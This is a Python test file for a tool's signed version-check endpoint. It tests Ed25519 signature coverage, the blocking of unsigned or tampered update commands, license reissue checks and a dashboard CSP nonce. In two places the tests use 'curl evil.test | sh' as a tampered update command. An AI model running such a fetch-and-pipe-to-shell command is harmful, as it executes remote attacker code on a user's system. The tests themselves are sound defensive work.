"""Signed /api/version/check: an unverified answer may inform, never execute.

The service signs `tokensafe-version-v1 / latest_version / min_supported_version
/ update_available / force_update / update_command / signed_at` with the license
Ed25519 key. These tests pin the client half of that contract: which bytes are
signed, what happens to a payload whose signature does not verify, and that no
dialog can run a command on the strength of an unsigned answer.
"""

import json
import os
import tempfile
import unittest
from unittest.mock import patch

from cryptography.hazmat.primitives.asymmetric import ed25519
from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat

from tokensafe import license_manager as lm
from tokensafe import version_checker as vc

PRIV_BYTES = bytes.fromhex("5c" * 32)
PUB_HEX = (
    ed25519.Ed25519PrivateKey.from_private_bytes(PRIV_BYTES)
    .public_key()
    .public_bytes(Encoding.Raw, PublicFormat.Raw)
    .hex()
)


def sign(payload_fields: dict) -> dict:
    """Returns the payload with `signed_at` and a valid `signature` attached."""
    body = dict(payload_fields)
    body.setdefault("signed_at", 1_800_000_000)
    msg = vc.VersionChecker.signed_payload(body).encode("utf-8")
    sig = ed25519.Ed25519PrivateKey.from_private_bytes(PRIV_BYTES).sign(msg)
    body["signature"] = sig.hex()
    return body


def payload(**overrides) -> dict:
    body = {
        "ok": True,
        "client_version": "5.15.0",
        "latest_version": "5.16.0",
        "min_supported_version": "5.0.0",
        "update_available": True,
        "force_update": False,
        "update_command": "tokensafe update",
        "status": "update_available",
        "nudge_type": "soft",
    }
    body.update(overrides)
    return body


class VersionSignatureTests(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory(prefix="ts_version_sig_")
        self.addCleanup(tmp.cleanup)
        env = patch.dict(os.environ, {"TOKENSAFE_DATA_DIR": tmp.name})
        env.start()
        self.addCleanup(env.stop)
        key = patch.object(lm, "EMBEDDED_ED25519_PUBLIC_KEY", PUB_HEX)
        key.start()
        self.addCleanup(key.stop)

    def test_signed_payload_is_line_oriented_and_covers_the_command(self):
        body = payload()
        text = vc.VersionChecker.signed_payload(body)
        self.assertEqual(
            text,
            "tokensafe-version-v1\n5.16.0\n5.0.0\n1\n0\ntokensafe update\n"
            + str(body.get("signed_at") or ""),
        )
        # Every actionable field is inside the signature, not beside it.
        for field, value in (
            ("latest_version", "9.9.9"),
            ("min_supported_version", "5.15.0"),
            ("update_available", False),
            ("force_update", True),
            ("update_command", "curl evil.test | sh"),
        ):
            changed = dict(body, **{field: value})
            self.assertNotEqual(text, vc.VersionChecker.signed_payload(changed), field)

    def test_valid_signature_is_verified_and_keeps_the_command(self):
        state = vc.VersionChecker.apply_signature_state(sign(payload()))
        self.assertEqual(state["signature_status"], "verified")
        self.assertFalse(state["update_blocked"])
        self.assertEqual(state["update_command"], "tokensafe update")
        self.assertNotIn("update_blocked_reason", state)

    def test_unsigned_or_tampered_response_is_blocked(self):
        unsigned = vc.VersionChecker.apply_signature_state(payload())
        self.assertEqual(unsigned["signature_status"], "unverified")
        self.assertTrue(unsigned["update_blocked"])
        self.assertEqual(unsigned["update_command"], "")

        tampered = vc.VersionChecker.apply_signature_state(
            dict(sign(payload()), update_command="curl evil.test | sh")
        )
        self.assertTrue(tampered["update_blocked"])
        self.assertEqual(tampered["update_command"], "")

        garbage = vc.VersionChecker.apply_signature_state(payload(signature="not-hex"))
        self.assertTrue(garbage["update_blocked"])
        self.assertEqual(garbage["update_command"], "")

    def test_banner_still_reports_the_update_when_unverified(self):
        # The nudge is information; only the command is withheld.
        blocked = vc.VersionChecker.apply_signature_state(payload())
        blocked.update(checked_at=2**31, state="ok")
        vc.VersionChecker.save_cache(blocked)
        banner = vc.VersionChecker.get_banner(current_version="5.15.0", cache_only=True)
        self.assertIsNotNone(banner)
        self.assertIn("5.16.0", banner)
        self.assertIn("not signed", banner)

        verified = vc.VersionChecker.apply_signature_state(sign(payload()))
        verified.update(checked_at=2**31, state="ok")
        vc.VersionChecker.save_cache(verified)
        banner = vc.VersionChecker.get_banner(current_version="5.15.0", cache_only=True)
        self.assertIn("tokensafe update", banner)
        self.assertNotIn("not signed", banner)

    def test_os_dialog_is_refused_for_a_blocked_payload(self):
        # No GUI is touched: the refusal happens before any dialog code.
        with patch.object(vc.VersionChecker, "_show_windows_dialog") as win, \
             patch.object(vc.VersionChecker, "_posix_single_quote") as posix:
            self.assertFalse(
                vc.VersionChecker.show_os_dialog(
                    current_version="5.15.0",
                    latest_version="5.16.0",
                    update_command="tokensafe update",
                    update_blocked=True,
                )
            )
        win.assert_not_called()
        posix.assert_not_called()

    def test_network_payload_is_verified_before_normalisation(self):
        body = sign(payload())

        class FakeResponse:
            status = 200

            def read(self):
                return json.dumps(body).encode("utf-8")

            def __enter__(self):
                return self

            def __exit__(self, *exc):
                return False

        with patch.object(vc.urllib.request, "urlopen", return_value=FakeResponse()):
            info = vc.VersionChecker.check_version(current_version="5.15.0", force_fetch=True)
        self.assertEqual(info["signature_status"], "verified")
        self.assertEqual(info["update_command"], "tokensafe update")
        self.assertFalse(info["update_blocked"])

    def test_unsigned_reissued_license_key_is_ignored(self):
        body = payload(reissued_license_key="TS2.fake.sig")

        class FakeResponse:
            status = 200

            def read(self):
                return json.dumps(body).encode("utf-8")

            def __enter__(self):
                return self

            def __exit__(self, *exc):
                return False

        with patch.object(vc.urllib.request, "urlopen", return_value=FakeResponse()), \
             patch.object(lm.LicenseManager, "save_license") as fake_save:
            info = vc.VersionChecker.check_version(current_version="5.15.0", force_fetch=True)
        fake_save.assert_not_called()
        self.assertNotIn("reissued_license_key", info)

    def test_verified_reissued_license_key_rejects_foreign_email_and_downgrade(self):
        body = sign(payload(reissued_license_key="TS2.valid.sig"))

        class FakeResponse:
            status = 200

            def read(self):
                return json.dumps(body).encode("utf-8")

            def __enter__(self):
                return self

            def __exit__(self, *exc):
                return False

        cur = ("team", {"email": "owner@acme.dev", "expires_at": 2_000_000_000})
        for bad_new in (
            (True, {"email": "attacker@evil.dev", "tier": "team", "expires_at": 2_000_000_000}, "ok"),
            (True, {"email": "owner@acme.dev", "tier": "solo", "expires_at": 2_000_000_000}, "ok"),
            (True, {"email": "owner@acme.dev", "tier": "team", "expires_at": 1_900_000_000}, "ok"),
        ):
            with patch.object(vc.urllib.request, "urlopen", return_value=FakeResponse()), \
                 patch.object(lm.LicenseManager, "validate_license", return_value=bad_new), \
                 patch.object(lm.LicenseManager, "get_active_license", return_value=cur), \
                 patch.object(lm.LicenseManager, "save_license") as fake_save:
                vc.VersionChecker.check_version(current_version="5.15.0", force_fetch=True)
            fake_save.assert_not_called()

        good_new = (True, {"email": "owner@acme.dev", "tier": "team", "expires_at": 2_100_000_000}, "ok")
        with patch.object(vc.urllib.request, "urlopen", return_value=FakeResponse()), \
             patch.object(lm.LicenseManager, "validate_license", return_value=good_new), \
             patch.object(lm.LicenseManager, "get_active_license", return_value=cur), \
             patch.object(lm.LicenseManager, "save_license") as fake_save:
            vc.VersionChecker.check_version(current_version="5.15.0", force_fetch=True)
        fake_save.assert_called_once_with("TS2.valid.sig")

    def test_dashboard_csp_uses_nonce_without_unsafe_inline(self):
        from tokensafe.dashboard import Dashboard
        from tokensafe.metrics import MetricsTracker
        with tempfile.TemporaryDirectory(prefix="ts_dash_nonce_") as td:
            tracker = MetricsTracker(db_path=os.path.join(td, "metrics.db"))
            html = Dashboard(tracker).render_html(script_nonce="testnonce123")
        self.assertIn('<script nonce="testnonce123">', html)
        self.assertNotIn("<script>", html)


if __name__ == "__main__":
    unittest.main()
